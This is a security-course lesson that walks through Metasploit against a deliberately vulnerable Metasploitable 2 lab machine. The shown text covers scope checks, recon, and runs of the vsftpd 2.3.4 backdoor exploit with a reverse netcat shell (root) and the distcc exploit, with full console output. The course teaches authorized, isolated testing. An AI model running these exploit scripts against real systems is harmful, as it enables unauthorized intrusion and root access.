# Lesson 22.7: Metasploit in the lab

Module 22: Authorized security testing · about 150 minutes · status: reviewed · facts checked 2026-12-05

## Why this matters

On July 3, 2011, Chris Evans, the author of the FTP server vsftpd, was told that the copy of `vsftpd-2.3.4.tar.gz` on the project's own download site had been altered. Someone had added a few lines: when a user name contained a smiley, `:)`, the server opened a command shell for whoever asked. Nothing hid the code. The download's signature no longer verified, which is how the change could be confirmed. Evans moved the downloads to a host he trusted more and published the bad file's hash. Metasploit's module for that backdoor, written the same week, says the altered archive was in place for about three days.

The deliberately vulnerable lab machine from the PC & lab setup view, Metasploitable 2, runs that backdoored build on purpose. In this lesson you point Metasploit at it, on a network that only your two lab machines share. You get a root shell in under a minute, and then you spend most of the lesson on the other side: what the run left on the target and on the wire, how to write detections for it, how to stop it, and how to prove the fix worked. The attack takes a handful of commands. The defense is the skill.

## Before you start

- Recall written authorization, scope and stop conditions from [Rules of engagement and safety](22-01_rules-of-engagement.md) (Lesson 22.1). This lab has its own written scope, and the first block writes it down.
- Recall host discovery and service scans with Nmap from [Reconnaissance and enumeration](22-02_recon.md) (Lesson 22.2). Here Nmap runs from inside Metasploit and its results go into a database.
- Recall the flaw chain, the module kinds and what a session is from [Exploitation fundamentals](22-04_exploitation.md) (Lesson 22.4). That lesson read about Metasploit from its documentation; this one runs it.
- Recall `tcpdump`, capture filters, and following a TCP stream with `tshark` from [Capturing and reading packets](../04_How_data_moves/04-06_packet-capture.md) (Lesson 4.6).
- Recall the parts of a Suricata rule, `suricata -r` on a capture and reading `eve.json` with `jq` from [Intrusion detection and prevention](../06_Network_defenses/06-06_ids-ips.md) (Lesson 6.6).

This lesson has two halves, and they need different machines.

- **The attack half** (the first two sections and the last) needs the Kali lab VM and the Metasploitable 2 target, NSLAB-MS2, built as the PC & lab setup page "Metasploitable 2: the lab's vulnerable target" describes: both on the VirtualBox internal network `nslab-target`, Kali's other two cables unplugged, Metasploit's database set up, and the target restored to its clean snapshot. If you haven't built them, read these sections with the course's real output.
- **The defender half** (the third section and Try it Parts 1 to 3) needs only your WSL2 Ubuntu 24.04 terminal with `suricata`, `jq`, `tcpdump` and `tshark` from the lessons above. The course's own capture of the attack is included as text, so everyone does this half.

The course ran the Kali blocks on December 5, 2026, on Kali 2026.1 with Metasploit Framework 6.4.135, Nmap 7.99 and tcpdump 4.99.6, against Metasploitable 2 restored to its clean snapshot. The WSL blocks ran the same day in WSL2 Ubuntu 24.04 with Suricata 7.0.3, TShark 4.2.2, tcpdump 4.99.4 and jq 1.7. Colors were removed from the console output. Times, process IDs, port numbers above 30000 and the random names Metasploit makes up differ on every run. The course's target received the address 10.66.6.100 and Kali 10.66.6.101; if yours differ, change them in every script.

Only NSLAB-MS2 is a target. Never point any command in this lesson at another address, and never move the target to a NAT, bridged or host-only adapter to "make something work".

## What you'll be able to do

- Keep a test's findings in a Metasploit workspace, filled by `db_nmap` and scanner modules.
- Choose a module, read its options, payload and check before running it, and manage the session it opens.
- Find the traces of an exploit run on the target and in a capture, and write Suricata rules that alert on them.
- Fix or remove the vulnerable service and prove the fix by repeating the same check and run.

## The console, workspaces and the database

### The problem

Jordan Lee (`jlee`) has written permission to test one lab machine. A test produces a pile of facts: which ports answered, which versions, which checks came back positive. Kept in a terminal's scrollback, they are gone by the time the report is due, and they mix with the next test's facts.

### One console, many modules, one database

The Metasploit Framework is a collection of small programs called modules and a console, `msfconsole`, that loads and runs them. Metasploit's documentation sorts the modules you will meet into four kinds. An **auxiliary module** gathers data or performs an administrative task without exploiting anything: a version scanner is one. An exploit module runs code on a vulnerable target. A payload is the code that runs on the target once the exploit has worked. A post module works through a session that already exists.

The console can store what it learns in a PostgreSQL database. On Kali that database doesn't start at boot, so each lab begins with `sudo msfdb start`. Inside the console, `db_status` says whether the connection is up.

A **workspace** is a named compartment in that database. Hosts, services and findings recorded while a workspace is active belong to it, so one engagement's facts never leak into another's. `workspace -a NAME` adds one and switches to it, `workspace NAME` switches, `workspace` alone lists them, and `workspace -d NAME` deletes one with everything in it.

Four commands fill and read the database:

- `db_nmap` runs Nmap with the options you give it and stores the hosts and services it finds.
- `hosts` lists the machines recorded so far.
- `services` lists their ports; `-p 21,445` narrows it to the ports you name.
- `vulns` lists the weaknesses that modules have recorded, with their references.

You pick a module with `use`, give it values with `set`, and start it with `run`. Most modules that talk to a target read its address from an option called `RHOSTS`. `setg` sets a value for every module in this console session, which saves repeating it for three scanners in a row.

You can type every command in this lesson at the console's `msf6 >` prompt, one at a time. The lesson puts them in files instead, so that a run can be repeated exactly. The next section explains those files.

![Metasploit's layout: msfconsole loads auxiliary, exploit, payload and post modules (use, set, run) and stores what it learns in a PostgreSQL database, started with msfdb, where a workspace keeps each engagement's hosts, services and findings apart.](assets/22-07-console-modules-db.svg)

### Worked example: scope first, then recon into a workspace

On Kali, open a terminal. The first block starts the database, writes the lab's scope to a file, and checks that Kali can reach the lab network and nothing else.

**Linux**

```bash
# Start PostgreSQL for Metasploit; Kali starts no services at boot
sudo msfdb start
# Make this lesson's folder on Kali and work in it
mkdir -p ~/m22lab/msf && cd ~/m22lab/msf
# Write scope.txt: the written limits for this lab
cat > scope.txt <<'EOF'
Lab: Northstar Lesson 22.7, Metasploit in the lab
Network: VirtualBox internal network nslab-target only
Target: NSLAB-MS2 (Metasploitable 2), the one address the host scan below finds
Allowed: an nmap service scan, and the Metasploit modules scanner/ftp/ftp_version,
  scanner/ftp/ftp_anonymous, scanner/smb/smb_version, exploit/unix/ftp/vsftpd_234_backdoor
  and exploit/unix/misc/distcc_exec
Stop if: Kali has a default route, or an address outside 10.66.6.0/24 answers
End: power the target off and restore its clean snapshot
EOF
# Show Kali's network cards: one is up, with an address in 10.66.6.0/24
ip -br addr
# Show Kali's routes: no line may start with "default"
ip route
# List the machines that answer on nslab-target
sudo nmap -sn -n 10.66.6.0/24
```

```text
[+] Starting database
lo               UNKNOWN        127.0.0.1/8 ::1/128
eth0             DOWN
eth1             DOWN
eth2             UP             10.66.6.101/24 fe80::c7b4:f299:75ba:21cd/64
10.66.6.0/24 dev eth2 proto kernel scope link src 10.66.6.101 metric 100
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-05 15:52 -0500
Nmap scan report for 10.66.6.2
Host is up (0.00022s latency).
MAC Address: 08:00:27:A2:F2:65 (Oracle VirtualBox virtual NIC)
Nmap scan report for 10.66.6.100
Host is up (0.00083s latency).
MAC Address: 00:0C:29:FA:DD:2A (VMware)
Nmap scan report for 10.66.6.101
Host is up.
Nmap done: 256 IP addresses (3 hosts up) scanned in 2.34 seconds
```

Kali has one card up, on 10.66.6.0/24, and its only route is to that network. There is no `default` line, so nothing Kali sends can leave the lab. Three machines answer: 10.66.6.2 is VirtualBox's DHCP server for this network, 10.66.6.100 carries the MAC address the setup page gave the target, and 10.66.6.101 is Kali itself. If you see a default route or a fourth address, stop: a cable is plugged in that shouldn't be.

The second block writes the recon steps to a file and hands the file to the console.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/msf
# Write recon.rc: a resource script, one console command per line
cat > recon.rc <<'RC'
workspace -a nslab
db_nmap -sV -n -T4 10.66.6.100
hosts
services
setg RHOSTS 10.66.6.100
use auxiliary/scanner/ftp/ftp_version
run
use auxiliary/scanner/ftp/ftp_anonymous
run
use auxiliary/scanner/smb/smb_version
run
services -p 21,445
vulns
exit
RC
# Start the console without its banner (-q) and run the script (-r)
msfconsole -q -r recon.rc
```

```text
[*] Processing recon.rc for ERB directives.
resource (recon.rc)> workspace -a nslab
[*] Added workspace: nslab
[*] Workspace: nslab
resource (recon.rc)> db_nmap -sV -n -T4 10.66.6.100
[*] Nmap: Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-05 15:53 -0500
[*] Nmap: Nmap scan report for 10.66.6.100
[*] Nmap: Host is up (0.00034s latency).
[*] Nmap: Not shown: 977 closed tcp ports (reset)
[*] Nmap: PORT     STATE SERVICE     VERSION
[*] Nmap: 21/tcp   open  ftp         vsftpd 2.3.4
[*] Nmap: 22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
[*] Nmap: 23/tcp   open  telnet      Linux telnetd
[*] Nmap: 25/tcp   open  smtp        Postfix smtpd
[*] Nmap: 53/tcp   open  domain      ISC BIND 9.4.2
[*] Nmap: 80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
[*] Nmap: 111/tcp  open  rpcbind     2 (RPC #100000)
[*] Nmap: 139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
[*] Nmap: 445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
[*] Nmap: 512/tcp  open  exec        netkit-rsh rexecd
[*] Nmap: 513/tcp  open  login       OpenBSD or Solaris rlogind
[*] Nmap: 514/tcp  open  shell       Netkit rshd
[*] Nmap: 1099/tcp open  java-rmi    GNU Classpath grmiregistry
[*] Nmap: 1524/tcp open  bindshell   Metasploitable root shell
[*] Nmap: 2049/tcp open  nfs         2-4 (RPC #100003)
[*] Nmap: 2121/tcp open  ftp         ProFTPD 1.3.1
[*] Nmap: 3306/tcp open  mysql       MySQL 5.0.51a-3ubuntu5
[*] Nmap: 5432/tcp open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
[*] Nmap: 5900/tcp open  vnc         VNC (protocol 3.3)
[*] Nmap: 6000/tcp open  X11         (access denied)
[*] Nmap: 6667/tcp open  irc         UnrealIRCd
[*] Nmap: 8009/tcp open  ajp13       Apache Jserv (Protocol v1.3)
[*] Nmap: 8180/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1
[*] Nmap: MAC Address: 00:0C:29:FA:DD:2A (VMware)
[*] Nmap: Service Info: Hosts:  metasploitable.localdomain, irc.Metasploitable.LAN; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
[*] Nmap: Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 12.39 seconds
/usr/share/metasploit-framework/vendor/bundle/ruby/3.3.0/gems/recog-3.1.29/lib/recog/fingerprint/regexp_factory.rb:34: warning: nested repeat operator '+' and '?' was replaced with '*' in regular expression
resource (recon.rc)> hosts

Hosts
=====

address      mac                name  os_name  os_flavor  os_sp  purpose  info  comments
-------      ---                ----  -------  ---------  -----  -------  ----  --------
10.66.6.100  00:0c:29:fa:dd:2a        Linux                      server

resource (recon.rc)> services
Services
========

host         port  proto  name         state  info                                        resource  parents
----         ----  -----  ----         -----  ----                                        --------  -------
10.66.6.100  21    tcp    ftp          open   vsftpd 2.3.4                                {}
10.66.6.100  22    tcp    ssh          open   OpenSSH 4.7p1 Debian 8ubuntu1 protocol 2.0  {}
10.66.6.100  23    tcp    telnet       open   Linux telnetd                               {}
10.66.6.100  25    tcp    smtp         open   Postfix smtpd                               {}
10.66.6.100  53    tcp    domain       open   ISC BIND 9.4.2                              {}
10.66.6.100  80    tcp    http         open   Apache httpd 2.2.8 (Ubuntu) DAV/2           {}
10.66.6.100  111   tcp    rpcbind      open   2 RPC #100000                               {}
10.66.6.100  139   tcp    netbios-ssn  open   Samba smbd 3.X - 4.X workgroup: WORKGROUP   {}
10.66.6.100  445   tcp    netbios-ssn  open   Samba smbd 3.X - 4.X workgroup: WORKGROUP   {}
10.66.6.100  512   tcp    exec         open   netkit-rsh rexecd                           {}
10.66.6.100  513   tcp    login        open   OpenBSD or Solaris rlogind                  {}
10.66.6.100  514   tcp    shell        open   Netkit rshd                                 {}
10.66.6.100  1099  tcp    java-rmi     open   GNU Classpath grmiregistry                  {}
10.66.6.100  1524  tcp    bindshell    open   Metasploitable root shell                   {}
10.66.6.100  2049  tcp    nfs          open   2-4 RPC #100003                             {}
10.66.6.100  2121  tcp    ftp          open   ProFTPD 1.3.1                               {}
10.66.6.100  3306  tcp    mysql        open   MySQL 5.0.51a-3ubuntu5                      {}
10.66.6.100  5432  tcp    postgresql   open   PostgreSQL DB 8.3.0 - 8.3.7                 {}
10.66.6.100  5900  tcp    vnc          open   VNC protocol 3.3                            {}
10.66.6.100  6000  tcp    x11          open   access denied                               {}
10.66.6.100  6667  tcp    irc          open   UnrealIRCd                                  {}
10.66.6.100  8009  tcp    ajp13        open   Apache Jserv Protocol v1.3                  {}
10.66.6.100  8180  tcp    http         open   Apache Tomcat/Coyote JSP engine 1.1         {}

resource (recon.rc)> setg RHOSTS 10.66.6.100
RHOSTS => 10.66.6.100
resource (recon.rc)> use auxiliary/scanner/ftp/ftp_version
resource (recon.rc)> run
[+] 10.66.6.100:21        - FTP Banner: '220 (vsFTPd 2.3.4)\x0d\x0a'
[*] 10.66.6.100:21        - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
resource (recon.rc)> use auxiliary/scanner/ftp/ftp_anonymous
resource (recon.rc)> run
[+] 10.66.6.100:21        - Anonymous Read-only access ()
[*] 10.66.6.100:21        - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
resource (recon.rc)> use auxiliary/scanner/smb/smb_version
resource (recon.rc)> run
[*] 10.66.6.100:445       - SMB Detected (versions: 1) (preferred dialect: ) (signatures: optional)
[+] 10.66.6.100:445       -   Host is running Unix
[*] 10.66.6.100:445       -   SMB signing is not required
[*] 10.66.6.100           - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
resource (recon.rc)> services -p 21,445
Services
========

host         port  proto  name         state  info                                                                                                                resource  parents
----         ----  -----  ----         -----  ----                                                                                                                --------  -------
10.66.6.100  21    tcp    ftp          open   vsFTPd 2.3.4                                                                                                        {}        tcp (21/tcp)
10.66.6.100  21    tcp    tcp          open                                                                                                                       {}
10.66.6.100  445   tcp    netbios-ssn  open   Samba smbd 3.X - 4.X workgroup: WORKGROUP                                                                           {}
10.66.6.100  445   tcp    smb          open   SMB Detected (versions: 1) (preferred dialect: ) (signatures: optional); Host is running Unix; Samba 3.0.20-Debian  {}

resource (recon.rc)> vulns

Vulnerabilities
===============

Timestamp                Host         Service                Resource  Name                         References
---------                ----         -------                --------  ----                         ----------
2026-12-05 20:53:47 UTC  10.66.6.100  ftp (21/tcp)           {}        Anonymous FTP Access         URL-https://en.wikipedia.org/wiki/File_Transfer_Protocol#Anonymous_FTP,CVE-1999-0497
2026-12-05 20:53:49 UTC  10.66.6.100  netbios-ssn (445/tcp)  {}        SMB Signing Is Not Required  URL-https://support.microsoft.com/en-us/help/161372/how-to-enable-smb-signing-in-windows-nt,URL-https://support.microsoft.com/en-us/help/887429/overview-of-server-message-block-signing

resource (recon.rc)> exit
```

Lines that begin `resource (recon.rc)>` are the console repeating each line of the file before running it. Read the rest in four steps.

- **`db_nmap`** found 23 open TCP ports among the 1,000 it tries by default, and `services` shows them stored. Port 21 is vsftpd 2.3.4, the version from the story above. Port 1524 is labeled as a root shell: this image is full of holes on purpose, and this lesson uses two of them. The second one, distcc on port 3632, isn't in this list, because the default scan doesn't try that port; the lead comes from the published guide to this image in Sources.
- **`ftp_version`** read the FTP banner, and **`ftp_anonymous`** found that the server lets anyone log in to read files without an account. Neither exploited anything. They asked the service questions any client may ask.
- **`smb_version`** identified Samba and noted that message signing is not required.
- **`services -p 21,445`** shows the scanners' results merged into the same table as Nmap's, and **`vulns`** already holds two findings with references, recorded by the scanner modules themselves.

The long line that starts with a file path and contains `warning:` comes from Ruby, the language Metasploit is written in, complaining about a pattern in a fingerprint library. It says warning, and nothing in the results depends on it.

Everything above is now in the `nslab` workspace. Close the console, open it tomorrow, type `workspace nslab` and `services`, and the table is still there.

### Check your understanding

1. What kind of module is `auxiliary/scanner/ftp/ftp_version`, and what did it do to the target that an ordinary FTP client couldn't?
2. Why does the first block print Kali's routes before anything is scanned?
3. Jordan starts a second test for a different client next week. What one command keeps its hosts and services apart from this lab's?

## Choosing, checking and running a module

### The problem

A service version is a lead and a module name is a temptation. Between the two sit the questions that [Exploitation fundamentals](22-04_exploitation.md) (Lesson 22.4)'s review table asked on paper: what exactly will this module send, what will it leave running, and how will I know the answer before it has done it?

### Search, info and options

`search` finds modules by words and by keywords such as `type:exploit`, `cve:2011` or `path:scanner/ftp`. Its table shows each module's disclosure date, a rank and whether it has a check. `info` followed by a module's name prints the page to read before anything else: the options, the description, the references, and the line `Check supported`. For this lesson's two modules, on the course's Kali, `info` gave these facts:

| | `exploit/unix/ftp/vsftpd_234_backdoor` | `exploit/unix/misc/distcc_exec` |
|---|---|---|
| What it uses | The backdoor added to the vsftpd 2.3.4 download in 2011 | distccd accepting jobs from anyone |
| Reference | CVE-2011-2523 | CVE-2004-2687 |
| Options | `RHOSTS`, and `RPORT` already set to 21 | `RHOSTS`, and `RPORT` already set to 3632 |
| Check supported | Yes | Yes |

distcc shares the work of compiling programs across machines: a client sends a compile job and the server, `distccd`, runs it. Its own security notes say that anyone who can connect to the server's port can run arbitrary commands on that machine as the user distccd runs as, unless access is limited.

`show options` inside a module lists two groups: the module's options and the payload's.

### Payloads, reverse shells and the handler

The payload decides what the target does once the flaw has been used. `show payloads` lists the ones a module accepts. Two shapes matter here. A bind payload makes the target listen on a port and wait for you to connect. A **reverse shell** makes the target open a connection back to you and attach a command shell to it. For a reverse payload you set `LHOST`, your own address, and `LPORT`, the port you will listen on. The part of the console that listens there and turns the incoming connection into a session is the **handler**.

Read the payload line before every run, because the module picks one if you don't. On the course's Kali, `use exploit/unix/ftp/vsftpd_234_backdoor` printed `Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp`. Its options, which you will see below, show what that default would do: start a web server on Kali and have the target fetch a program from it and run it. That is a much bigger footprint than this lab needs. The lesson sets `cmd/unix/reverse_netcat` instead, which the payload list describes as "Unix Command Shell, Reverse TCP (via netcat)": one command line on the target, which cleans up after itself.

A payload doesn't have to open a shell at all. `cmd/unix/generic` runs one command you name in its `CMD` option and reports what came back. The second run below uses it.

### Check before run

`check` asks a module whether the target looks vulnerable without running the payload. Metasploit's guide for module authors defines what it may answer, and each answer is a **check code**. Three of them matter in this lesson:

- **Appears** means the module inferred it from passive signs such as a version or a banner.
- **Vulnerable** means the check got hard evidence by actually using the flaw.
- **Unknown** means it couldn't find out, for example because nothing answered.

So a check is not automatically harmless. A check that answers Vulnerable has, by definition, done something to the target. The same guide describes a helper that many modules include: it runs the check automatically at the start of `run` and refuses to continue when the answer is Safe, Unsupported or Unknown (this lesson meets only the last). You will see its line, `Running automatic check`, in the output.

### Sessions

When a payload connects, the console registers a session and gives it a number. The lesson's scripts use four forms of the `sessions` command, all from its help text:

- `sessions -l` lists the active sessions.
- `sessions -i 1` interacts with session 1 at the keyboard.
- `sessions -i 1 -c "id"` runs one command on session 1 and returns.
- `sessions -K` terminates them all.

The scripts start the exploit with `run -z`, after which the console reports the session as created in the background and moves to the next line. As [Exploitation fundamentals](22-04_exploitation.md) (Lesson 22.4) said, a session is a connection. It is not permission to do anything the scope doesn't list.

### Resource scripts

A **resource script** is a text file of console commands, one per line. `msfconsole -r FILE` runs it at startup, and the console's own `resource FILE` command runs one at any time. The console's help adds that such a file may also hold Ruby code between `<ruby>` tags, which is why each run starts by saying it is processing the file for ERB directives. `makerc FILE` goes the other way: it saves the commands you have typed since the console started, so an interactive session becomes a script. Rapid7's notes on the console say a script saved as `~/.msf4/msfconsole.rc` runs every time the console starts.

Scripts matter for the same reason the workspace does. A test you can rerun line for line is a test you can repeat after the fix, and a script in the report shows exactly what was sent.

One more tool ships with the framework: `msfvenom`. Its help calls it a standalone payload generator. It writes a payload out in a chosen format on its own, without a module. This lesson builds no payload file. You will see a payload anyway, as text, when you read the capture.

### Worked example: a backdoor, a check and a root shell

Still on Kali. This block starts a packet capture in the background, then runs the first module. The capture is for the next section; leave it running until the block after this one stops it.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/msf
# Find the name of Kali's card on nslab-target (the one with a 10.66.6 address)
IF=$(ip -br addr | awk '$3 ~ /^10\.66\.6\./ {print $1}')
# Refresh sudo's timer so the background capture doesn't stop to ask for a password
sudo -v
# Record the lab's traffic on four ports to run.pcap in the background: no name lookups (-n), written as it arrives (-U), file owned by you (-Z)
sudo tcpdump -i "$IF" -n -U -Z "$(id -un)" -w run.pcap "host 10.66.6.100 and tcp and (port 21 or port 6200 or port 4444 or port 3632)" 2>tcpdump.log &
# Give the capture two seconds to start
sleep 2
# Write vsftpd.rc: pick the module, read it, check, choose a payload, run, look around, close
cat > vsftpd.rc <<'RC'
workspace nslab
use exploit/unix/ftp/vsftpd_234_backdoor
show options
set RHOSTS 10.66.6.100
check
set PAYLOAD cmd/unix/reverse_netcat
set LHOST 10.66.6.101
set LPORT 4444
run -z
sessions -l
sessions -i 1 -c "id"
sessions -i 1 -c "ps -ef | grep -E 'vsftpd|nc 10' | grep -v grep"
sessions -i 1 -c "netstat -tlnp | grep -E ':21 |:6200 '"
sessions -i 1 -c "tail -n 3 /var/log/vsftpd.log"
sessions -K
exit
RC
# Run the script
msfconsole -q -r vsftpd.rc
```

```text
[*] Processing vsftpd.rc for ERB directives.
resource (vsftpd.rc)> workspace nslab
[*] Workspace: nslab
resource (vsftpd.rc)> use exploit/unix/ftp/vsftpd_234_backdoor
[*] Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp
resource (vsftpd.rc)> show options

Module options (exploit/unix/ftp/vsftpd_234_backdoor):

   Name    Current Setting  Required  Description
   ----    ---------------  --------  -----------
   RHOSTS                   yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT   21               yes       The target port (TCP)

Payload options (cmd/linux/http/x86/meterpreter_reverse_tcp):

   Name            Current Setting  Required  Description
   ----            ---------------  --------  -----------
   FETCH_COMMAND   CURL             yes       Command to fetch payload (Accepted: CURL, FTP, TFTP, TNFTP, WGET)
   FETCH_DELETE    false            yes       Attempt to delete the binary after execution
   FETCH_FILELESS  none             yes       Attempt to run payload without touching disk by using anonymous handles, requires Linux ≥3.17 (for Python variant also Python ≥3.8, tested shells are sh, bash, zsh) (Accepted: none, python3.8+, shell-search, shell)
   FETCH_SRVHOST                    no        Local IP to use for serving payload
   FETCH_SRVPORT   8080             yes       Local port to use for serving payload
   FETCH_URIPATH                    no        Local URI to use for serving payload
   LHOST                            yes       The listen address (an interface may be specified)
   LPORT           4444             yes       The listen port

   When FETCH_COMMAND is one of CURL,GET,WGET:

   Name        Current Setting  Required  Description
   ----        ---------------  --------  -----------
   FETCH_PIPE  false            yes       Host both the binary payload and the command so it can be piped directly to the shell.

   When FETCH_FILELESS is none:

   Name                Current Setting  Required  Description
   ----                ---------------  --------  -----------
   FETCH_FILENAME      NeiPMVYk         no        Name to use on remote system when storing payload; cannot contain spaces or slashes
   FETCH_WRITABLE_DIR  ./               yes       Remote writable dir to store payload; cannot contain spaces

Exploit target:

   Id  Name
   --  ----
   0   Linux/Unix Command

View the full module info with the info, or info -d command.

resource (vsftpd.rc)> set RHOSTS 10.66.6.100
RHOSTS => 10.66.6.100
resource (vsftpd.rc)> check
[*] 10.66.6.100:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 10.66.6.100:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
resource (vsftpd.rc)> set PAYLOAD cmd/unix/reverse_netcat
PAYLOAD => cmd/unix/reverse_netcat
resource (vsftpd.rc)> set LHOST 10.66.6.101
LHOST => 10.66.6.101
resource (vsftpd.rc)> set LPORT 4444
LPORT => 4444
resource (vsftpd.rc)> run -z
[*] Started reverse TCP handler on 10.66.6.101:4444
[*] 10.66.6.100:21 - Running automatic check ("set AutoCheck false" to disable)
[*] 10.66.6.100:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 10.66.6.100:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
[+] 10.66.6.100:21 - Backdoor has been spawned!
[*] Command shell session 1 opened (10.66.6.101:4444 -> 10.66.6.100:34192) at 2026-12-05 15:54:14 -0500
[*] Session 1 created in the background.
resource (vsftpd.rc)> sessions -l

Active sessions
===============

  Id  Name  Type            Information  Connection
  --  ----  ----            -----------  ----------
  1         shell cmd/unix               10.66.6.101:4444 -> 10.66.6.100:34192 (10.66.6.100)

resource (vsftpd.rc)> sessions -i 1 -c "id"
[*] Running 'id' on shell session 1 (10.66.6.100)
uid=0(root) gid=0(root)

resource (vsftpd.rc)> sessions -i 1 -c "ps -ef | grep -E 'vsftpd|nc 10' | grep -v grep"
[*] Running 'ps -ef | grep -E 'vsftpd|nc 10' | grep -v grep' on shell session 1 (10.66.6.100)
nobody    4673  4672  0 15:54 ?        00:00:00 vsftpd
root      4676  4672  0 15:54 ?        00:00:00 nc 10.66.6.101 4444

resource (vsftpd.rc)> sessions -i 1 -c "netstat -tlnp | grep -E ':21 |:6200 '"
[*] Running 'netstat -tlnp | grep -E ':21 |:6200 '' on shell session 1 (10.66.6.100)
tcp        0      0 0.0.0.0:21              0.0.0.0:*               LISTEN      4369/xinetd
tcp        0      0 0.0.0.0:6200            0.0.0.0:*               LISTEN      4672/sh

resource (vsftpd.rc)> sessions -i 1 -c "tail -n 3 /var/log/vsftpd.log"
[*] Running 'tail -n 3 /var/log/vsftpd.log' on shell session 1 (10.66.6.100)
Sat Dec  5 15:54:02 2026 [pid 4669] CONNECT: Client "10.66.6.101"
Sat Dec  5 15:54:07 2026 [pid 4671] CONNECT: Client "10.66.6.101"
Sat Dec  5 15:54:07 2026 [pid 4673] CONNECT: Client "10.66.6.101"

resource (vsftpd.rc)> sessions -K
[*] Killing all sessions...
[*] 10.66.6.100 - Command shell session 1 closed.
resource (vsftpd.rc)> exit
```

- **`show options`** before any `set` shows the default payload and everything it would need: a fetch command, a server port, a file name to store on the target. The script replaces it three lines later.
- **`check`** answered that the target *appears* vulnerable, and says why: the banner. It did not try the backdoor.
- **`run -z`** started the handler on Kali's port 4444, repeated the check, and reported `Backdoor has been spawned!` and a command shell session from the target's port 34192 to Kali's 4444. The target called Kali, as a reverse shell does.
- **`id`** through the session answered `uid=0(root)`. The FTP service was started as root, so the shell it handed out is root's.
- The **`ps`**, **`netstat`** and **`tail`** lines are the first look at what the run left on the target. The next section reads them.
- **`sessions -K`** closed the session. Close what you open.

The second module needs no session to make its point.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/msf
# Write distcc.rc: check, then a payload that runs one command and opens no session
cat > distcc.rc <<'RC'
workspace nslab
use exploit/unix/misc/distcc_exec
set RHOSTS 10.66.6.100
check
set PAYLOAD cmd/unix/generic
set CMD id
run
vulns
exit
RC
# Run the script
msfconsole -q -r distcc.rc
# Stop the capture; the interrupt signal (-INT) lets tcpdump finish the file
sudo pkill -INT -x tcpdump
# Give it a second to close the file
sleep 1
# Show tcpdump's own count of what it captured
cat tcpdump.log
# Show the capture file
ls -l run.pcap
```

```text
[*] Processing distcc.rc for ERB directives.
resource (distcc.rc)> workspace nslab
[*] Workspace: nslab
resource (distcc.rc)> use exploit/unix/misc/distcc_exec
[*] No payload configured, defaulting to cmd/unix/reverse_bash
resource (distcc.rc)> set RHOSTS 10.66.6.100
RHOSTS => 10.66.6.100
resource (distcc.rc)> check
[+] 10.66.6.100:3632 - The target is vulnerable. Remote code execution via distcc confirmed
/usr/share/metasploit-framework/vendor/bundle/ruby/3.3.0/gems/recog-3.1.29/lib/recog/fingerprint/regexp_factory.rb:34: warning: nested repeat operator '+' and '?' was replaced with '*' in regular expression
resource (distcc.rc)> set PAYLOAD cmd/unix/generic
PAYLOAD => cmd/unix/generic
resource (distcc.rc)> set CMD id
CMD => id
resource (distcc.rc)> run
[*] 10.66.6.100:3632 - stdout: uid=1(daemon) gid=1(daemon) groups=1(daemon)
[*] Exploit completed, but no session was created.
resource (distcc.rc)> vulns

Vulnerabilities
===============

Timestamp                Host         Service                Resource  Name                                     References
---------                ----         -------                --------  ----                                     ----------
2026-12-05 20:53:47 UTC  10.66.6.100  ftp (21/tcp)           {}        Anonymous FTP Access                     URL-https://en.wikipedia.org/wiki/File_Transfer_Protocol#Anonymous_FTP,CVE-1999-0497
2026-12-05 20:53:49 UTC  10.66.6.100  netbios-ssn (445/tcp)  {}        SMB Signing Is Not Required              URL-https://support.microsoft.com/en-us/help/161372/how-to-enable-smb-signing-in-windows-nt,URL-https://support.microsoft.com/en-us/help/887429/overview-of-server-message-block-signing
2026-12-05 20:54:02 UTC  10.66.6.100  ftp (21/tcp)           {}        VSFTPD 2.3.4 Backdoor Command Execution  CVE-2011-2523,OSVDB-73573,URL-http://pastebin.com/AetT9sS5,URL-http://scarybeastsecurity.blogspot.com/2011/07/alert-vsftpd-download-backdoored.html
2026-12-05 20:54:45 UTC  10.66.6.100  (3632/tcp)             {}        DistCC Daemon Command Execution          CVE-2004-2687,OSVDB-13378,URL-http://distcc.samba.org/security.html

resource (distcc.rc)> exit
tcpdump: listening on eth2, link-type EN10MB (Ethernet), snapshot length 262144 bytes
106 packets captured
106 packets received by filter
0 packets dropped by kernel
-rw-r----- 1 kali kali 10399 Dec  5 15:54 run.pcap
```

This time `check` answered that the target *is* vulnerable, with "Remote code execution via distcc confirmed". That is the Vulnerable code: to confirm it, the check ran a command on the target. The capture in the next section shows which one.

With `cmd/unix/generic` and `CMD` set to `id`, `run` printed the command's output, `uid=1(daemon)`, and then `Exploit completed, but no session was created.` With this payload that last line is the expected ending and not a failure: the payload ran one command and opened nothing. The account differs from the first run because each flaw hands out the account its service runs as. `vulns` now lists four findings; the two new ones were recorded by the checks. tcpdump counted 106 packets, and `run.pcap` belongs to you.

### Check your understanding

4. `check` answered "appears to be vulnerable" for vsftpd and "is vulnerable" for distcc. What did each check do to earn its word?
5. You forget to set `LHOST` and `LPORT` to match a reverse payload. The exploit works on the target, yet no session appears. Why?
